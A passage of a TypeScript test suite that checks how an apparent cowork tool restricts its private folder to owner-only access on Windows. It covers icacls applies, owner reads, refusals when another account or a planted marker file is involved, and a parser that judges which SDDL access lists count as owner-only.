      windowsTools({ owners: { [dir]: ANOTHER_ACCOUNT } });
      const tools = execFile.getMockImplementation()!;
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        const paths = cmd === POWERSHELL ? ownerReadPaths(opts.env) : undefined;
        if (paths === undefined || paths.length !== 1 || !isProbe(paths[0])) return tools(cmd, args, opts, cb);
        const [probe] = paths;
        const aside = path.join(dir, 'aside');
        try {
          fs.renameSync(probe, aside);
        } catch (err) {
          attempts.push((err as NodeJS.ErrnoException).code ?? 'failed');
          return tools(cmd, args, opts, cb);
        }
        attempts.push('moved');
        fs.writeFileSync(probe, 'theirs');
        theirs.add(fs.lstatSync(probe, { bigint: true }).ino);
        const answer = ownerReadAnswer(paths, (entry) => (theirs.has(fs.lstatSync(entry, { bigint: true }).ino) ? ANOTHER_ACCOUNT : USER));
        fs.rmSync(probe);
        fs.renameSync(aside, probe);
        return cb(null, answer);
      });

      const refusal = await asWindowsProcess({ profile, temp }, () => refusalOf(restrictToOwnerOnWindows(dir, WINDOWS)));

      expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
      expect(attempts).toEqual(['EBUSY']);
      expect(control.exclusiveOpens).toEqual([{ entry: expect.stringMatching(/\.cowork-owner-probe-[0-9a-f]{12}$/), flags: expect.any(Number) }]);
      expect(applies()).toEqual([]);
      expect(warnings(KEEPS_NO_MODES)).toEqual([]);
      expect(fs.readdirSync(dir)).toEqual([]);
    });

    // Root can create a file in a folder without its owner's write bit.
    it.skipIf(process.getuid?.() === 0)('refuses it when no probe can be made there', async () => {
      const dir = mindshubOnShare();
      fs.chmodSync(dir, 0o500);
      windowsTools({ owners: { [dir]: ANOTHER_ACCOUNT }, probeOwner: 'S-1-22-1-1000' });
      try {
        const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

        expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
        expect(probes()).toEqual([]);
        expect(applies()).toEqual([]);
      } finally {
        fs.chmodSync(dir, 0o700);
      }
    });
  });

  it('uses a folder whose owner reads as Everyone on a volume with no security, which records no owner, and reports that', async () => {
    const dir = mindshub();
    windowsTools({ owners: { [dir]: 'WD' }, probeOwner: 'WD', applyFails: true, keepsAccessLists: false });

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual(USED_AS_IT_IS);

    expect(applies()).toEqual([]);
    // A local volume: the volume's own flag decides, not a probe.
    expect(probes()).toEqual([]);
    expect(volumeQuestions()).toHaveLength(1);
    expect(warnings(KEEPS_NO_MODES)).toHaveLength(1);
  });

  /* Constrained Language mode can't ask for the volume's flag. No standard
   * account can make Everyone an NTFS folder's owner, so that owner points at
   * a FAT or exFAT drive, and the refusal names that mode and such a drive
   * rather than another account. */
  it('refuses an unknown volume under Constrained Language even when Everyone owns it', async () => {
    const dir = mindshub();
    windowsTools({ owners: { [dir]: 'WD' }, probeOwner: 'WD', applyFails: true, volumeFileSystem: 'Unknown', languageMode: 'ConstrainedLanguage' });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'constrained-language', entry: dir });
    expect((refusal as Error).message).toMatch(/Constrained Language mode.*FAT and exFAT/);
    expect(probes()).toEqual([]);
    expect(applies()).toEqual([]);
    expect(volumeQuestions()).toHaveLength(1);
  });

  it('refuses an entry inside the folder another account owns, naming it, before the list', async () => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o755);
    windowsTools({ owners: { [config]: ANOTHER_ACCOUNT } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'another-owner', entry: config });
    expect(ownerReads).toEqual([[dir, config]]);
    expect(applies()).toEqual([]);
  });

  it.each([
    ['the folder', (dir: string) => dir],
    ['an entry inside it', (dir: string) => folder(path.join(dir, 'config'), 0o755)],
  ])('refuses %s whose owner Windows will not show the user, naming it', async (_case, hidden) => {
    const dir = mindshub();
    const entry = hidden(dir);
    windowsTools({ owners: { [entry]: 'denied' } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'owner-unreadable', entry });
    expect(applies()).toEqual([]);
  });

  /* The check below config needs its marker's owner. Reading it with config's
   * and tasks' saves a PowerShell run at every task. */
  it('reads the owners of the files it is also asked about with the entries once the list is on, and returns their verdicts', async () => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    const mine = write(path.join(config, '.hard-links-cut'), 0o600, MARKER_BODY);
    const theirs = write(path.join(config, 'theirs'), 0o600);
    const hidden = write(path.join(config, 'hidden'), 0o600);
    const missing = path.join(config, '.hard-links-cut.done');
    windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT, [hidden]: 'denied' } });

    const listed = await restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'], alsoRead: [mine, missing, theirs, hidden] });

    expect(listed).toEqual({
      ownershipRecorded: true,
      closedThisRun: true,
      ownersAfterList: new Map([[mine, 'accepted'], [theirs, 'another-owner'], [hidden, 'owner-unreadable']]),
    });
    expect(ownerReads).toEqual([[dir, config], [config, path.join(dir, 'tasks'), mine, theirs, hidden]]);
  });

  it('refuses a link among the entries before asking anyone', async () => {
    const dir = mindshub();
    fs.symlinkSync(folder(path.join(root, 'elsewhere'), 0o755), path.join(dir, 'tasks'));
    windowsTools();

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'link', entry: path.join(dir, 'tasks') });
    expect(execFile).not.toHaveBeenCalled();
  });

  it('makes each missing entry once the list is on, and reads its owner then', async () => {
    const dir = mindshub();
    windowsTools();

    await restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] });

    expect([fs.statSync(path.join(dir, 'config')).isDirectory(), fs.statSync(path.join(dir, 'tasks')).isDirectory()]).toEqual([true, true]);
    expect(ownerReads).toEqual([[dir], [path.join(dir, 'config'), path.join(dir, 'tasks')]]);
    // The apply saves the folder's list, then restores the owner-only one.
    expect(execFile.mock.calls.map(([cmd]) => cmd)).toEqual([WHOAMI, POWERSHELL, ICACLS, ICACLS, WHOAMI, POWERSHELL]);
  });

  it('refuses an entry another account made while the folder was still open, read once the list is on', async () => {
    const dir = mindshub();
    const tasks = path.join(dir, 'tasks');
    const owners: Record<string, string> = {};
    windowsTools({
      owners,
      duringApply: () => {
        fs.mkdirSync(tasks);
        owners[tasks] = ANOTHER_ACCOUNT;
      },
    });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'another-owner', entry: tasks });
  });

  it('refuses when the owners can’t be read once the list is on', async () => {
    const dir = mindshub();
    let reads = 0;
    windowsTools();
    const answer = execFile.getMockImplementation()!;
    execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null) => void) => {
      if (cmd === POWERSHELL && ownerReadPaths(opts.env) !== undefined && ++reads === 2) return cb(new Error('powershell failed'));
      return answer(cmd, args, opts, cb);
    });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'access-list', entry: dir });
  });

  it.each([
    ['whoami reports no SID and Windows can’t say', { user: null, keepsAccessLists: null }],
    ['Get-Acl fails and the volume keeps access lists', { ownerReadFails: true, keepsAccessLists: true }],
  ])('refuses when %s', async (_case, tools: Tools) => {
    const dir = mindshub();
    windowsTools(tools);

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    expect(refusal).toMatchObject({ refusal: 'access-list', entry: dir });
    expect(applies()).toEqual([]);
  });

  it('uses a folder on a volume with no access lists as it is, with a warning, and reports that, when the owners can’t be read there', async () => {
    const dir = mindshub();
    windowsTools({ ownerReadFails: true, keepsAccessLists: false });

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual(USED_AS_IT_IS);

    expect(applies()).toEqual([]);
    expect(warnings(KEEPS_NO_MODES)).toHaveLength(1);
  });

  it.each([
    ['NTFS', true], ['ReFS', true], ['FAT', false], ['FAT16', false], ['FAT32', false], ['exFAT', false],
  ] as const)('asks for the filesystem name on the exact resolved path under Constrained Language (%s)', async (volumeFileSystem, keeps) => {
    const short = String.raw`C:\Users\RUNNER~1\mounted\project`;
    const resolved = String.raw`C:\Users\runneradmin\mounted\project`;
    control.reparsePoints.set(short, resolved);
    windowsTools({ languageMode: 'ConstrainedLanguage', volumeFileSystem });

    expect(await volumeKeepsAccessLists(short)).toBe(keeps);
    expect(volumeQuestions()).toHaveLength(1);
    const [, args, opts] = volumeQuestions()[0];
    const script = powershellScript(args as string[]);
    expect(script).toContain('$p = $env:COWORK_PRIVATE_DIR');
    expect(script).toContain('Get-CimInstance -ClassName Win32_Directory');
    expect(script).toContain("Name='");
    expect(script).not.toContain('Get-Volume');
    expect(script).toMatch(/-ExpandProperty FSName(?:\s|$)/);
    expect((opts as { env: Record<string, string> }).env.COWORK_PRIVATE_DIR).toBe(resolved);
  });

  it.each(['Unknown', '', '14', 'NTFS\r\nexFAT'])('refuses an unrecognized or ambiguous filesystem answer %j', async (volumeFileSystem) => {
    const dir = mindshub();
    windowsTools({ languageMode: 'ConstrainedLanguage', volumeFileSystem });
    await expect(volumeKeepsAccessLists(dir)).rejects.toMatchObject({ refusal: 'constrained-language', entry: dir });
  });

  it('refuses an unresolved path without querying its drive letter', async () => {
    const dir = path.join(mindshub(), 'missing');
    windowsTools({ languageMode: 'ConstrainedLanguage', volumeFileSystem: 'exFAT' });
    await expect(volumeKeepsAccessLists(dir)).rejects.toMatchObject({ refusal: 'constrained-language', entry: dir });
    expect(volumeQuestions()).toEqual([]);
  });

  it.each([
    ['the owners can’t be read', { ownerReadFails: true }],
    ['icacls fails', { applyFails: true }],
  ])('refuses an unknown volume when %s and the Storage cmdlet cannot identify it under Constrained Language', async (_case, tools: Tools) => {
    const dir = mindshub();
    windowsTools({ ...tools, languageMode: 'ConstrainedLanguage' });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'constrained-language', entry: dir });
    expect(volumeQuestions()).toHaveLength(1);
  });

  it('rejects when PowerShell reports no language mode it knows, before asking for the volume’s flag', async () => {
    const dir = mindshub();
    windowsTools({ languageMode: 'True', keepsAccessLists: true });

    await expect(volumeKeepsAccessLists(dir)).rejects.toThrow('Windows did not report the PowerShell language mode');
    expect(volumeQuestions()).toEqual([]);
  });

  it('reapplies the policy on every visit whose list is not owner-only, and leaves an older build’s marker alone', async () => {
    const dir = mindshub();
    const older = write(path.join(dir, '.owner-only-access'), 0o600, 'previous version');
    windowsTools();

    await restrictToOwnerOnWindows(dir, WINDOWS);
    windowsTools(); // The inherited list has returned between tasks.
    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(2);
    expect(fs.readFileSync(older, 'utf8')).toBe('previous version');
  });

  it('applies an owner-only list once more when no finished apply was recorded, then leaves it alone, and reports that it closed the folder only in the run that applied it', async () => {
    const dir = mindshub();
    windowsTools({ saved: OWNER_ONLY });

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual(LISTED);
    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual({ ...LISTED, closedThisRun: false });

    expect(applies()).toHaveLength(1);
    const scratch = execFile.mock.calls
      .filter(([cmd, args]) => cmd === ICACLS && (args as string[]).includes('/save'))
      .map(([, args]) => path.dirname((args as string[])[2]));
    expect(scratch.length).toBeGreaterThan(0);
    for (const folder of scratch) expect(fs.existsSync(folder)).toBe(false);
  });

  it('rechecks the root receipt after icacls returns from reading a repaired ACL', async () => {
    const dir = mindshub();
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    const answer = execFile.getMockImplementation()!;
    const marker = path.join(dir, '.owner-only-list');
    execFile.mockImplementation((cmd: string, args: string[], ...rest: unknown[]) => {
      if (cmd === ICACLS && args.includes('/save')) fs.rmSync(marker, { force: true });
      return answer(cmd, args, ...rest);
    });

    const second = await restrictToOwnerOnWindows(dir, { ...WINDOWS, deferMarker: true });
    expect(second.closedThisRun).toBe(true);
    expect(fs.existsSync(marker)).toBe(false);
  });

  it('invalidates both receipts before a config-only repair and forces a full walk', async () => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    const marker = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, MARKER_BODY);
    const rootMarker = path.join(dir, '.owner-only-list');
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    const theirs = write(path.join(config, 'theirs'), 0o600);
    const list = `D:AI(A;OICI;FA;;;LS)(A;OICIID;FA;;;${USER})`;
    const duringApply = vi.fn(() => [fs.existsSync(rootMarker), fs.existsSync(marker)]);
    windowsTools({ saved: OWNER_ONLY, owners: { [config]: { sddl: `O:${USER}G:${USER}${list}` }, [theirs]: ANOTHER_ACCOUNT }, lists: { [config]: list }, duringApply });

    const repaired = await restrictToOwnerOnWindows(dir, { ...WINDOWS, deferMarker: true, entries: ['config'], alsoRead: [marker] });
    expect(duringApply).toHaveReturnedWith([false, false]);
    expect(repaired.closedThisRun).toBe(true);
    expect(await checkPrivateTreeOnce(config, { ...WINDOWS, closedThisRun: repaired.closedThisRun, markerOwners: repaired.ownersAfterList })).toMatchObject({ kind: 'refused', entry: theirs });
    expect(fs.existsSync(rootMarker)).toBe(false);
    windowsTools({ saved: OWNER_ONLY });
    expect((await restrictToOwnerOnWindows(dir, { ...WINDOWS, deferMarker: true })).closedThisRun).toBe(true);
  });

  it('applies the list again to a folder whose recorded apply names another folder', async () => {
    const dir = mindshub();
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    // The same name, now a different folder: a copy, or one made again.
    const moved = path.join(root, 'moved');
    fs.renameSync(dir, moved);
    fs.mkdirSync(dir);
    fs.copyFileSync(path.join(moved, '.owner-only-list'), path.join(dir, '.owner-only-list'));

    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(2);
  });

  /* Another account that could write the folder while it was open could plant
   * a file that names the folder's identity at the marker's name, then cut
   * the first apply short, as an entry below whose list denies the user
   * WRITE_DAC does. The marker's owner is read with the folder's. */
  it.each([
    ['another account owns', ANOTHER_ACCOUNT],
    ['whose owner Windows will not show the user', 'denied'],
  ] as const)('applies the list again when a file %s holds the finished apply’s name, with its owner read with the folder’s', async (_case, owner) => {
    const dir = mindshub();
    const marker = path.join(dir, '.owner-only-list');
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    ownerReads = [];
    windowsTools({ saved: OWNER_ONLY, owners: { [marker]: owner } });

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual(LISTED);

    expect(applies()).toHaveLength(2);
    expect(ownerReads).toEqual([[dir, marker]]);
  });

  it('applies the list again when the finished apply’s file has a second name', async () => {
    const dir = mindshub();
    const marker = path.join(dir, '.owner-only-list');
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    fs.linkSync(marker, path.join(root, 'second-name'));

    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(2);
    expect(fs.lstatSync(marker).nlink).toBe(1);
  });

  it('records the finished apply under its second name when a folder holds the first, then leaves the list alone', async () => {
    const dir = mindshub();
    const taken = folder(path.join(dir, '.owner-only-list'), 0o755);
    windowsTools({ saved: OWNER_ONLY });

    await restrictToOwnerOnWindows(dir, WINDOWS);
    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(1);
    expect(fs.statSync(taken).isDirectory()).toBe(true);
    expect(fs.readFileSync(path.join(dir, '.owner-only-list.done'), 'utf8')).toContain('"ino"');
  });

  it('applies the list, with a warning, when other entries hold both of the marker’s names', async () => {
    const dir = mindshub();
    folder(path.join(dir, '.owner-only-list'), 0o755);
    folder(path.join(dir, '.owner-only-list.done'), 0o755);
    windowsTools({ saved: OWNER_ONLY });

    await restrictToOwnerOnWindows(dir, WINDOWS);
    windowsTools(); // The inherited list has returned between tasks.
    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(2);
    expect(warnings('private_files_could_not_record_an_owner_only_list')).toHaveLength(2);
  });

  it('records no finished apply when icacls fails', async () => {
    const dir = mindshub();
    windowsTools({ saved: OWNER_ONLY, applyFails: true });

    await expect(restrictToOwnerOnWindows(dir, WINDOWS)).rejects.toBeInstanceOf(PrivateFolderError);

    expect(fs.readdirSync(dir)).toEqual([]);
  });

  it('applies the list again to a folder swapped in while icacls ran', async () => {
    const dir = mindshub();
    windowsTools({
      saved: OWNER_ONLY,
      duringApply: () => {
        fs.renameSync(dir, path.join(root, 'swapped-out'));
        fs.mkdirSync(dir);
      },
    });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    execFile.mockClear();
    windowsTools({ saved: OWNER_ONLY });

    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(1);
  });

  it('applies the list again once inheritance came back', async () => {
    const dir = mindshub();
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    execFile.mockClear();
    windowsTools({ saved: `${OWNER_ONLY.replace('D:PAI', 'D:AI')}(A;OICIID;0x1200a9;;;BU)` });

    await restrictToOwnerOnWindows(dir, WINDOWS);

    expect(applies()).toHaveLength(1);
  });

  /* The same fixtures cowork-server and anton pin, so the three copies of the
   * rule cannot drift apart. */
  it.each([
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, true],
    [`D:AI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, false],
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(A;OICIID;0x1200a9;;;BU)`, USER, false],
    ['D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;OW)', USER, false],
    ['D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;LA)', 'S-1-5-21-1-2-3-500', true],
    // The owner-only list replaces every other grant, whoever added it, OWNER RIGHTS included.
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(A;OICI;0x1200a9;;;S-1-5-21-9-9-9-1500)`, USER, false],
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(A;OICI;FA;;;OW)`, USER, false],
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(OA;OICI;FA;bf967aba-0de6-11d0-a285-00aa003049e2;;S-1-5-21-9-9-9-1500)`, USER, false],
    // A deny entry only takes rights away, so it may name anyone.
    [`D:PAI(D;OICI;FA;;;S-1-5-21-9-9-9-1500)(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, true],
    // A lesser grant to one of the three gives no other account anything.
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(A;;0x1200a9;;;${USER})`, USER, true],
    [`D:PAI(A;OICI;FA;;;S-1-5-18)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, true],
    // A callback entry's condition sits in parentheses of its own. The list is
    // read whole or not at all, so an entry with a condition, wherever it is,
    // leaves the list to the apply, which writes none.
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(XA;OICI;FA;;;WD;(Member_of {SID(WD)}))`, USER, false],
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})(ZA;OICI;FA;bf967aba-0de6-11d0-a285-00aa003049e2;;WD;(Member_of {SID(WD)}))`, USER, false],
    [`D:PAI(XA;OICI;FA;;;WD;(Member_of {SID(WD)}))(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, false],
    [`D:PAI(XD;OICI;FA;;;WD;(Member_of {SID(WD)}))(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, false],
    // SYSTEM and Administrators by their SIDs rather than the aliases Windows writes, as anton reads them.
    [`D:PAI(A;OICI;FA;;;S-1-5-18)(A;OICI;FA;;;S-1-5-32-544)(A;OICI;FA;;;${USER})`, USER, true],
    // Each ACE flag is two letters: `CIOI` grants both and inherits, `OICIIO` is inherit-only.
    [`D:PAI(A;CIOI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, true],
    [`D:PAI(A;OICIIO;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, false],
    // NP stops the grant one level down, which gives no other account anything.
    [`D:PAI(A;OICINP;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, true],
    // Windows writes full control as FA; a hex mask does not count.
    [`D:PAI(A;OICI;0x1f01ff;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, USER, false],
  ])('reads %s for %s as owner-only: %s', (sddl, user, expected) => {
    expect(sddlIsOwnerOnly(sddl, user, MACHINE_DOMAIN)).toBe(expected);
  });

  it.each([
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;S-1-5-21-9-9-9-1002)`, false],
    [`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICIIO;FA;;;${USER})`, false],
    ['not an access list', false],
    // What `icacls /save` writes: the folder's name, then its list.
    [`\ufeff.claude-mindshub\r\n${OWNER_ONLY}\r\n`, true],
    [`\ufeff.claude-mindshub\r\n${OWNER_ONLY}(A;OICI;FA;;;OW)\r\n`, false],
    // A list that ends inside an entry, or holds something other than entries, isn't read.
    [`${OWNER_ONLY}(A;OICI;FA;;;SY`, false],
    [`${OWNER_ONLY}X(A;OICI;FA;;;WD)`, false],
  ])('reads %j as owner-only: %s', (sddl, expected) => {
    expect(sddlIsOwnerOnly(sddl, USER)).toBe(expected);
  });

  /* SDDL writes these accounts and groups by alias. None is SYSTEM,
   * Administrators or the user, so each leaves the list to the apply, which
   * writes none of them, and the next check passes. anton and cowork-server
   * pin the same aliases. */
  it.each(['OW', 'LS', 'NS', 'AU', 'BU', 'WD', 'CO', 'IU'])('reads a grant to %s beside the three owners as not owner-only', (alias) => {
    expect(sddlIsOwnerOnly(`${OWNER_ONLY}(A;OICI;0x1200a9;;;${alias})`, USER)).toBe(false);
  });

  /* Otherwise every task would apply it again and rewrite every checkout below. */
  it.each([
    ['nothing', ''],
    ['an inherited list', INHERITED],
    ['OWNER RIGHTS', 'D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;OW)'],
    ['deny and allow entries for another account, and a grant with a condition', `D:PAI(D;OICI;0x2;;;LS)(A;OICI;0x1200a9;;;LS)(A;OICI;FA;;;${USER})(XA;;FA;;;WD;(Member_of {SID(BA)}))`],
  ])('builds an owner-only list from %s that passes its own check', (_case, current) => {
    expect(sddlIsOwnerOnly(ownerOnlySddl(current, USER), USER)).toBe(true);
  });

  it('builds the owner-only list with the folder’s own deny entries first, and drops inherited and conditional deny entries', () => {
    const current = `D:PAI(A;OICI;FA;;;OW)(D;OICI;0x2;;;LS)(D;OICIID;0x2;;;NS)(XD;OICI;FA;;;WD;(Member_of {SID(WD)}))(A;OICIID;0x1200a9;;;BU)`;

    expect(ownerOnlySddl(current, USER)).toBe(`D:PAI(D;OICI;0x2;;;LS)(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`);
  });

  it.each([
    ['S-1-5-21-1-2-3-500', 'LA', true],
    ['S-1-5-21-1-2-3-501', 'LG', true],
    ['S-1-5-21-1-2-3-1001', 'LA', false],
  ])('reads the user %s written as %s: %s', (sid, alias, expected) => {
    expect(sddlIsOwnerOnly(`D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${alias})`, sid, MACHINE_DOMAIN)).toBe(expected);
  });

  /* `LA` and `LG` name this computer's own Administrator and Guest, also on a
   * computer joined to a domain, whose accounts with RID 500 and 501 are other
   * accounts; where the computer's account domain could not be read, they
   * count as other accounts. */
  it.each([
    ['a domain user with RID 501, beside a read grant to this computer’s Guest', `D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;S-1-5-21-9-9-9-501)(A;;FR;;;LG)`, 'S-1-5-21-9-9-9-501', MACHINE_DOMAIN, false],
    ['a domain user with RID 500, written as LA', 'D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;LA)', 'S-1-5-21-9-9-9-500', MACHINE_DOMAIN, false],
    ['this computer’s own Administrator, written as LA', 'D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;LA)', `${MACHINE_DOMAIN}-500`, MACHINE_DOMAIN, true],
    ['this computer’s own Administrator, where its account domain could not be read', 'D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;LA)', `${MACHINE_DOMAIN}-500`, null, false],
  ])('reads LA and LG as the user only for this computer’s own account: %s', (_case, sddl, user, machineDomain, expected) => {
    expect(sddlIsOwnerOnly(sddl, user, machineDomain)).toBe(expected);
  });

  it('rejects an access-list failure so the caller can stop private writes', async () => {
    const dir = mindshub();
    windowsTools({ applyFails: true, keepsAccessLists: true });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    expect(refusal).toMatchObject({ refusal: 'access-list', entry: dir, cause: expect.objectContaining({ message: 'icacls failed' }) });
    expect(fs.readdirSync(dir)).toEqual([]);
  });

  it.each([
    [false, 'resolves'],
    [true, 'rejects'],
    [null, 'rejects'],
  ] as const)('on an icacls failure, a volume whose access-list flag reads %j %s', async (keepsAccessLists, outcome) => {
    const dir = mindshub();
    windowsTools({ applyFails: true, keepsAccessLists });
    const result = restrictToOwnerOnWindows(dir, WINDOWS);
    if (outcome === 'resolves') await expect(result).resolves.toEqual(USED_AS_IT_IS);
    else await expect(result).rejects.toMatchObject({ refusal: 'access-list' });
    const volume = volumeQuestions();
    expect(volume).toHaveLength(1);
    const [, args, opts] = volume[0];
    expect((opts as { env: Record<string, string> }).env.COWORK_PRIVATE_DIR).toBe(dir);
    const script = powershellScript(args as string[]);
    expect(script).toContain('GetVolumePathNameW');
    expect(script).not.toContain('DriveInfo');
  });

  it('never runs on linux', async () => {
    const dir = mindshub();
    await restrictToOwnerOnWindows(dir, LINUX);
    expect(execFile).not.toHaveBeenCalled();
  });

  describe('a home outside the profile', () => {
    let profile: string;
    beforeEach(() => {
      profile = folder(path.join(root, 'profile'), 0o700);
    });

    it('gets the owner-only list on its real path when a link moves it out of the profile', async () => {
      const real = folder(path.join(root, 'other-drive', 'cowork'), 0o755);
      const linked = path.join(profile, '.cowork');
      fs.symlinkSync(real, linked);
      windowsTools();

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(applies()).toEqual([[ICACLS, [path.dirname(real), '/restore', expect.any(String), '/L', '/Q'], expect.anything(), expect.any(Function)]]);
    });

    it('refuses a home outside the profile another account owns', async () => {
      const real = folder(path.join(root, 'other-drive', 'cowork'), 0o755);
      windowsTools({ owners: { [real]: 'S-1-5-21-9-9-9-1002' } });

      await expect(restrictHomeOutsideProfile(real, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'another-owner' });
      expect(applies()).toEqual([]);
    });

    it('leaves a home inside the profile to the profile’s own list, and does nothing off Windows', async () => {
      const inside = folder(path.join(profile, '.cowork'), 0o755);
      windowsTools();

      await restrictHomeOutsideProfile(inside, { ...WINDOWS, profile });
      await restrictHomeOutsideProfile(path.join(root, 'anywhere'), { ...LINUX, profile });

      expect(execFile).not.toHaveBeenCalled();
    });

    /* POSIX's pin reads a home's owner every time and refuses one another
     * account owns, so nothing Cowork writes goes there. Windows' pin refuses
     * one by the verdict the boot step's owner read gave. */
    it('makes every later pin of a home outside the profile another account owns refuse it, as POSIX’s pin does', async () => {
      const theirs = folder(path.join(root, 'other-drive', 'theirs'), 0o755);
      const mine = folder(path.join(root, 'other-drive', 'mine'), 0o755);
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT } });
      expect(pinPrivateDir(theirs, WINDOWS)).toEqual({ ownershipRecorded: true, closedThisRun: false });

      await expect(restrictHomeOutsideProfile(theirs, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'another-owner', entry: theirs });
      await restrictHomeOutsideProfile(mine, { ...WINDOWS, profile });

      expect(() => pinPrivateDir(theirs, WINDOWS)).toThrow(new PrivateFolderError('another-owner', theirs));
      expect(pinPrivateDir(mine, WINDOWS)).toEqual({ ownershipRecorded: true, closedThisRun: false });
    });

    /* The writers that pin nothing first, as the active-account record and
     * the server record, and every reader, stop there too. */
    it('reads and writes no file in a home outside the profile once the boot step found another account owns it', async () => {
